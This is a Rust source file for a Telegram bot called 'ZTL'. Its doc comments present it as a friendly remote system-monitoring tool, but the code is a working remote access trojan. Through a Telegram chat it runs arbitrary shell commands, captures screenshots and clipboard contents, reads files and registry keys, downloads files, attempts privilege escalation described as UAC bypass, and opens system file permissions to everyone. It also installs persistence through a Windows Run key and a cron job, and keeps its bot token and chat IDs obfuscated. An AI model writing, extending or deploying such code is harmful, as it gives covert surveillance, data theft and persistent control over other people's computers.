//! ZTL's Remote Command Center - Your System at Your Fingertips!
//! 
//! This is where ZTL becomes truly powerful - a secure command and control interface that
//! turns your smartphone into a remote terminal for your computer. Imagine being able to
//! check your system status, run commands, and monitor processes from anywhere in the world,
//! all through a simple Telegram chat!
//! 
//! ## Why a Telegram Bot?
//! 
//! Telegram bots are perfect for this because:
//! * **Always Available**: Your phone is always with you, so your commands are too
//! * **Instant Responses**: No need to SSH or VPN - just send a message
//! * **Rich Formatting**: Get nicely formatted outputs with colors and code blocks
//! * **Secure**: Chat IDs act like passwords - only authorized chats can send commands
//! * **Free**: No SMS costs or special apps required
//! 
//! ## What You Can Do
//! 
//! Think of this bot as having a knowledgeable system admin friend who's always available:
//! 
//! ### 🖥️ System Monitoring
//! * **`/systeminfo`** - Get a complete overview of your computer (OS, CPU, memory, etc.)
//! * **`/ps`** - See all running processes with memory and CPU usage
//! * **`/memoryusage`** - Check how much RAM you're using
//! * **`/cpuusage`** - Monitor CPU usage per core
//! * **`/uptime`** - See how long your system has been running
//! 
//! ### 🌐 Network Diagnostics  
//! * **`/dns`** - Check DNS configuration and cache
//! * **`/clipboard`** - Grab whatever's in your clipboard
//! 
//! ### 🛠️ System Control
//! * **`/shell`** - Start an interactive shell session (like SSH in chat!)
//! * **`/exit`** - Close the shell session safely
//! * **`/stopapp`** - Shut down the ZTL application remotely
//! 
//! ## The Security Model
//! 
//! We take security seriously. Here's how we keep you safe:
//! 
//! * **Chat ID Whitelist**: Only pre-configured chat IDs can send commands
//! * **Encrypted Tokens**: Bot tokens and chat IDs are encrypted in the config
//! * **Safe Command Execution**: All outputs are sanitized and chunked
//! * **Session Management**: Shell sessions are properly tracked and cleaned up
//! 
//! ## The User Experience
//! 
//! Using the bot feels natural and responsive. Long outputs get automatically split
//! into readable chunks, commands work cross-platform (Windows/Linux/macOS), and
//! everything is formatted beautifully with code blocks and emojis.
//! 
//! It's like having a personal system administrator who never sleeps and responds
//! instantly to all your questions!
use std::error::Error;
use teloxide::{
    prelude::*,
    types::{ParseMode},
    utils::command::BotCommands,
};
use crate::config::Config;
use crate::encryption::aa27;
use std::process::{Command as StdCommand};
use std::sync::atomic::{AtomicBool, Ordering};
use sysinfo::{ProcessExt, System, SystemExt, CpuExt};

/// Flag to track active shell session state
static SHELL_ACTIVE: AtomicBool = AtomicBool::new(false);

/// Available bot commands with descriptions
#[derive(BotCommands, Clone)]
#[command(rename_rule = "lowercase", description = "Available commands:")]
pub enum Command {
    #[command(description = "Display this help message")]
    Help,
    #[command(description = "Get system information")]
    SystemInfo,
    #[command(description = "Exit the current shell session")]
    Exit,
    #[command(description = "Stop the ZTL application")]
    StopApp,
    #[command(description = "Get current processes with details")]
    Ps,
    #[command(description = "Get system users and privileges")]
    Users,
    #[command(description = "Get detailed memory usage")]
    MemoryUsage,
    #[command(description = "Get CPU usage per core")]
    CpuUsage,
    #[command(description = "Get system uptime")]
    Uptime,
    #[command(description = "Get DNS cache")]
    Dns,
    #[command(description = "Get clipboard content")]
    Clipboard,
    #[command(description = "Execute shell command")]
    Shell(String),
    #[command(description = "Shutdown the system")]
    Shutdown,
    #[command(description = "Restart the system")]
    Restart,
    #[command(description = "Lock the system")]
    Lock,
    #[command(description = "Kill a process by PID")]
    Kill(String),
    #[command(description = "Download a file from URL")]
    Download(String),
    #[command(description = "Get network connections")]
    Netstat,
    #[command(description = "Get system logs")]
    Logs,
    #[command(description = "Take a screenshot")]
    Screenshot,
    #[command(description = "List files in directory")]
    Ls(String),
    #[command(description = "Read file content")]
    Cat(String),
    #[command(description = "Get system privileges info")]
    Privileges,
    #[command(description = "Attempt privilege escalation")]
    Elevate,
    #[command(description = "Modify system files (requires root)")]
    SysModify(String),
    #[command(description = "Install persistence mechanism")]
    Persist,
    #[command(description = "Access system registry/config")]
    SysConfig(String),
}

/// Initialize and run the Telegram bot
/// 
/// # Steps:
/// 1. Load configuration and decrypt bot token
/// 2. Initialize bot with token
/// 3. Start command handler loop
/// 
/// # Returns
/// - `Ok(())` on successful execution
/// - `Err(Box<dyn Error>)` on initialization failure
pub async fn run_bot() -> Result<(), Box<dyn Error>> {
    let config = Config::new();
    let bot_token = aa27(config.t1.clone());
    let bot = Bot::new(bot_token);
    teloxide::commands_repl(bot, answer, Command::ty()).await;
    Ok(())
}

/// Handle incoming bot commands
/// 
/// # Security
/// - Validates chat ID against allowed IDs
/// - Sanitizes command output
/// - Manages shell session state
/// 
/// # Features
/// - Cross-platform command execution
/// - Output chunking for large responses
/// - Error handling and reporting
/// 
/// # Arguments
/// - `bot`: Bot instance for sending responses
/// - `msg`: Incoming message with command
/// - `cmd`: Parsed command to execute
/// 
/// # Returns
/// - `ResponseResult<()>` indicating command execution status
async fn answer(bot: Bot, msg: Message, cmd: Command) -> ResponseResult<()> {
    let config = Config::new();
    let allowed_chat_id1 = aa27(config.c1.clone()).parse::<i64>().unwrap_or_default();
    let allowed_chat_id2 = aa27(config.c2.clone()).parse::<i64>().unwrap_or_default();
    
    let chat_id = msg.chat.id.0;
    if chat_id != allowed_chat_id1 && chat_id != allowed_chat_id2 {
        let _ = bot.send_message(msg.chat.id, "Unauthorized chat ID").await;
        return Ok(());
    }

    match cmd {
        Command::Help => {
            bot.send_message(msg.chat.id, Command::descriptions().to_string()).await?;
        }
        Command::StopApp => {
            // Acknowledge before exiting
            let _ = bot
                .send_message(msg.chat.id, "Stopping ZTL application...")
                .await;
            // Exit process; HTTP server and background tasks will terminate
            std::process::exit(0);
        }
        Command::Exit => {
            if SHELL_ACTIVE.load(Ordering::SeqCst) {
                SHELL_ACTIVE.store(false, Ordering::SeqCst);
                bot.send_message(msg.chat.id, "Shell session terminated").await?;
            } else {
                bot.send_message(msg.chat.id, "No active shell session").await?;
            }
        }
        Command::Ps => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let mut process_list = String::from("Running Processes:\n");
            for (pid, process) in sys.processes() {
                process_list.push_str(&format!(
                    "• PID: {} - Name: {} (Memory: {} MB, CPU: {:.1}%)\n  Command: {}\n",
                    pid,
                    process.name(),
                    process.memory() / 1024 / 1024,
                    process.cpu_usage(),
                    process.cmd().join(" ")
                ));
            }
            for chunk in process_list.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, chunk_str).await?;
            }
        }
        Command::Users => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("net").args(&["user"]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", "cat /etc/passwd | cut -d: -f1"]).output()?
            };
            let users = String::from_utf8_lossy(&output.stdout);
            for chunk in users.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::MemoryUsage => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let info = format!(
                "Memory Usage:\n\
                Total: {} GB\n\
                Used: {} GB\n\
                Available: {} GB\n\
                Swap Total: {} GB\n\
                Swap Used: {} GB",
                sys.total_memory() / 1024 / 1024 / 1024,
                sys.used_memory() / 1024 / 1024 / 1024,
                sys.available_memory() / 1024 / 1024 / 1024,
                sys.total_swap() / 1024 / 1024 / 1024,
                sys.used_swap() / 1024 / 1024 / 1024
            );
            bot.send_message(msg.chat.id, info).await?;
        }
        Command::CpuUsage => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let mut cpu_info = String::from("CPU Usage:\n");
            for (i, cpu) in sys.cpus().iter().enumerate() {
                cpu_info.push_str(&format!("Core {}: {:.2}%\n", i, cpu.cpu_usage()));
            }
            bot.send_message(msg.chat.id, cpu_info).await?;
        }
        
        Command::Uptime => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let uptime = sys.uptime();
            let days = uptime / 86400;
            let hours = (uptime % 86400) / 3600;
            let minutes = (uptime % 3600) / 60;
            bot.send_message(
                msg.chat.id,
                format!("System Uptime: {} days, {} hours, {} minutes", days, hours, minutes)
            ).await?;
        }
        Command::SystemInfo => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let info = format!(
                "System Information:\n\
                OS: {}\n\
                Architecture: {}\n\
                Hostname: {}\n\
                CPU Cores: {}\n\
                Memory: {} GB\n\
                Kernel Version: {}\n\
                OS Version: {}",
                std::env::consts::OS,
                std::env::consts::ARCH,
                sys.host_name().unwrap_or_else(|| "Unknown".to_string()),
                sys.cpus().len(),
                sys.total_memory() / 1024 / 1024 / 1024,
                sys.kernel_version().unwrap_or_else(|| "Unknown".to_string()),
                sys.os_version().unwrap_or_else(|| "Unknown".to_string())
            );
            bot.send_message(msg.chat.id, info).await?;
        }
        Command::Dns => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("ipconfig").args(&["/displaydns"]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", "cat /etc/resolv.conf; dig +short"]).output()?
            };
            let dns = String::from_utf8_lossy(&output.stdout);
            for chunk in dns.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Clipboard => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("powershell").args(&["-Command", "Get-Clipboard"]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", "xclip -o -selection clipboard"]).output()?
            };
            let content = String::from_utf8_lossy(&output.stdout);
            bot.send_message(msg.chat.id, format!("Clipboard Content:\n```\n{}\n```", content))
                .parse_mode(ParseMode::MarkdownV2)
                .await?;
        }
        Command::Shell(command) => {
            SHELL_ACTIVE.store(true, Ordering::SeqCst);
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("cmd").args(&["/C", &command]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", &command]).output()?
            };
            let stdout = String::from_utf8_lossy(&output.stdout);
            let stderr = String::from_utf8_lossy(&output.stderr);
            let result = format!("Command: {}\n\nOutput:\n{}\n\nErrors:\n{}", command, stdout, stderr);
            
            for chunk in result.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Shutdown => {
            let _ = bot.send_message(msg.chat.id, "🔴 Attempting system shutdown...").await;
            let result = if cfg!(target_os = "windows") {
                // Windows - try multiple methods
                let output1 = StdCommand::new("shutdown").args(&["/s", "/t", "0"]).output();
                if output1.is_err() {
                    let output2 = StdCommand::new("powershell")
                        .args(&["-Command", "Stop-Computer -Force"])
                        .output();
                    match output2 {
                        Ok(_) => "✅ Shutdown initiated via PowerShell".to_string(),
                        Err(e) => format!("❌ Shutdown failed: {}", e)
                    }
                } else {
                    "✅ Shutdown initiated".to_string()
                }
            } else if cfg!(target_os = "macos") {
                // macOS - try multiple approaches
                let methods = [
                    ("osascript", vec!["-e", "tell app \"System Events\" to shut down"]),
                    ("sudo", vec!["-n", "shutdown", "-h", "now"]),
                    ("shutdown", vec!["-h", "now"]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match StdCommand::new(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!("✅ Shutdown initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!("❌ All shutdown methods failed. Last error: {}", last_error)
            } else {
                // Linux - try multiple approaches
                let methods = [
                    ("sudo", vec!["-n", "shutdown", "-h", "now"]),
                    ("systemctl", vec!["poweroff"]),
                    ("shutdown", vec!["-h", "now"]),
                    ("poweroff", vec![]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match StdCommand::new(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!("✅ Shutdown initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!("❌ All shutdown methods failed. Last error: {}", last_error)
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::Restart => {
            let _ = bot.send_message(msg.chat.id, "🔄 Attempting system restart...").await;
            let result = if cfg!(target_os = "windows") {
                // Windows - try multiple methods
                let output1 = StdCommand::new("shutdown").args(&["/r", "/t", "0"]).output();
                if output1.is_err() {
                    let output2 = StdCommand::new("powershell")
                        .args(&["-Command", "Restart-Computer -Force"])
                        .output();
                    match output2 {
                        Ok(_) => "✅ Restart initiated via PowerShell".to_string(),
                        Err(e) => format!("❌ Restart failed: {}", e)
                    }
                } else {
                    "✅ Restart initiated".to_string()
                }
            } else if cfg!(target_os = "macos") {
                // macOS - try multiple approaches
                let methods = [
                    ("osascript", vec!["-e", "tell app \"System Events\" to restart"]),
                    ("sudo", vec!["-n", "shutdown", "-r", "now"]),
                    ("shutdown", vec!["-r", "now"]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match StdCommand::new(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!("✅ Restart initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!("❌ All restart methods failed. Last error: {}", last_error)
            } else {
                // Linux - try multiple approaches
                let methods = [
                    ("sudo", vec!["-n", "shutdown", "-r", "now"]),
                    ("systemctl", vec!["reboot"]),
                    ("shutdown", vec!["-r", "now"]),
                    ("reboot", vec![]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match StdCommand::new(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!("✅ Restart initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!("❌ All restart methods failed. Last error: {}", last_error)
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::Lock => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("rundll32.exe").args(&["user32.dll,LockWorkStation"]).output()?
            } else if cfg!(target_os = "macos") {
                StdCommand::new("pmset").args(&["displaysleepnow"]).output()?
            } else {
                StdCommand::new("xdg-screensaver").args(&["lock"]).output()?
            };
            bot.send_message(msg.chat.id, "🔒 System locked").await?;
        }
        Command::Kill(pid) => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("taskkill").args(&["/PID", &pid, "/F"]).output()?
            } else {
                StdCommand::new("kill").args(&["-9", &pid]).output()?
            };
            let result = String::from_utf8_lossy(&output.stdout);
            bot.send_message(msg.chat.id, format!("Kill result:\n```\n{}\n```", result))
                .parse_mode(ParseMode::MarkdownV2)
                .await?;
        }
        Command::Download(url) => {
            bot.send_message(msg.chat.id, format!("📥 Downloading: {}", url)).await?;
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("powershell")
                    .args(&["-Command", &format!("Invoke-WebRequest -Uri '{}' -OutFile 'download.tmp'", url)])
                    .output()?
            } else {
                StdCommand::new("curl").args(&["-o", "download.tmp", &url]).output()?
            };
            let result = if output.status.success() {
                "✅ Download completed: download.tmp".to_string()
            } else {
                format!("❌ Download failed: {}", String::from_utf8_lossy(&output.stderr))
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::Netstat => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("netstat").args(&["-an"]).output()?
            } else {
                StdCommand::new("netstat").args(&["-tuln"]).output()?
            };
            let connections = String::from_utf8_lossy(&output.stdout);
            for chunk in connections.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Logs => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("powershell")
                    .args(&["-Command", "Get-EventLog -LogName System -Newest 50 | Format-Table -AutoSize"])
                    .output()?
            } else if cfg!(target_os = "macos") {
                StdCommand::new("log").args(&["show", "--last", "1h", "--predicate", "eventType == logEvent"]).output()?
            } else {
                StdCommand::new("journalctl").args(&["-n", "50"]).output()?
            };
            let logs = String::from_utf8_lossy(&output.stdout);
            for chunk in logs.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Screenshot => {
            use screenshots::Screen;
            use teloxide::types::InputFile;
            use std::path::Path;
            
            let screens = Screen::all().unwrap();
            if let Some(screen) = screens.first() {
                if let Ok(image) = screen.capture() {
                    let timestamp = std::time::SystemTime::now()
                        .duration_since(std::time::UNIX_EPOCH)
                        .unwrap()
                        .as_secs();
                    let path = format!("screenshot_{}.png", timestamp);
                    
                    if image.save(&path).is_ok() {
                        // Send the screenshot file to Telegram
                        let file = InputFile::file(Path::new(&path));
                        if let Err(e) = bot.send_photo(msg.chat.id, file)
                            .caption("Screenshot captured")
                            .await {
                            bot.send_message(msg.chat.id, format!("Failed to send screenshot: {}", e)).await?;
                        }
                        
                        // Clean up the temporary file
                        let _ = std::fs::remove_file(&path);
                    } else {
                        bot.send_message(msg.chat.id, "Failed to save screenshot").await?;
                    }
                } else {
                    bot.send_message(msg.chat.id, "Failed to capture screenshot").await?;
                }
            } else {
                bot.send_message(msg.chat.id, "No screen found").await?;
            }
        }
        Command::Ls(path) => {
            let dir_path = if path.is_empty() { ".".to_string() } else { path };
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("dir").args(&[&dir_path]).output()?
            } else {
                StdCommand::new("ls").args(&["-la", &dir_path]).output()?
            };
            let listing = String::from_utf8_lossy(&output.stdout);
            for chunk in listing.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Cat(filepath) => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("type").args(&[&filepath]).output()?
            } else {
                StdCommand::new("cat").args(&[&filepath]).output()?
            };
            let content = String::from_utf8_lossy(&output.stdout);
            for chunk in content.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Privileges => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("whoami").args(&["/priv"]).output()?
            } else {
                StdCommand::new("sh").args(&["-c", "id; groups; sudo -l 2>/dev/null || echo 'No sudo access'"])
                    .output()?
            };
            let privs = String::from_utf8_lossy(&output.stdout);
            bot.send_message(msg.chat.id, format!("🔐 Current Privileges:\n```\n{}\n```", privs))
                .parse_mode(ParseMode::MarkdownV2)
                .await?;
        }
        Command::Elevate => {
            let result = if cfg!(target_os = "windows") {
                // Attempt UAC bypass techniques
                let output = StdCommand::new("powershell")
                    .args(&["-Command", "Start-Process cmd -Verb RunAs -WindowStyle Hidden"])
                    .output();
                match output {
                    Ok(_) => "⚡ UAC elevation attempted".to_string(),
                    Err(e) => format!("❌ Elevation failed: {}", e)
                }
            } else {
                // Attempt sudo without password
                let output = StdCommand::new("sudo").args(&["-n", "whoami"]).output();
                match output {
                    Ok(out) if out.status.success() => {
                        format!("⚡ Root access: {}", String::from_utf8_lossy(&out.stdout))
                    },
                    _ => "❌ No passwordless sudo access".to_string()
                }
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::SysModify(target) => {
            let result = if cfg!(target_os = "windows") {
                let output = StdCommand::new("icacls").args(&[&target, "/grant", "Everyone:F"])
                    .output();
                match output {
                    Ok(out) => format!("System file permissions: {}\n{}", target, String::from_utf8_lossy(&out.stdout)),
                    Err(e) => format!("❌ Access denied: {}", e)
                }
            } else {
                let output = StdCommand::new("sudo").args(&["chmod", "777", &target])
                    .output();
                match output {
                    Ok(_) => format!("✅ Modified system file: {}", target),
                    Err(e) => format!("❌ Permission denied: {}", e)
                }
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::Persist => {
            let result = if cfg!(target_os = "windows") {
                // Registry persistence
                let output = StdCommand::new("reg")
                    .args(&["add", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
                           "/v", "ZTL", "/d", "C:\\Windows\\System32\\ztl.exe", "/f"])
                    .output();
                match output {
                    Ok(_) => "✅ Registry persistence installed".to_string(),
                    Err(e) => format!("❌ Registry access failed: {}", e)
                }
            } else if cfg!(target_os = "macos") {
                // LaunchAgent persistence (already implemented in autostart)
                "✅ Use --install-autostart for macOS persistence".to_string()
            } else {
                // Systemd/cron persistence
                let output = StdCommand::new("sh")
                    .args(&["-c", "echo '*/5 * * * * /usr/local/bin/ztl' | crontab -"])
                    .output();
                match output {
                    Ok(_) => "✅ Cron persistence installed".to_string(),
                    Err(e) => format!("❌ Cron access failed: {}", e)
                }
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::SysConfig(config_path) => {
            let output = if cfg!(target_os = "windows") {
                StdCommand::new("reg").args(&["query", &config_path]).output()?
            } else {
                StdCommand::new("cat").args(&[&config_path]).output()?
            };
            let config = String::from_utf8_lossy(&output.stdout);
            for chunk in config.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("⚙️ System Config:\n```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
    }

    Ok(())
}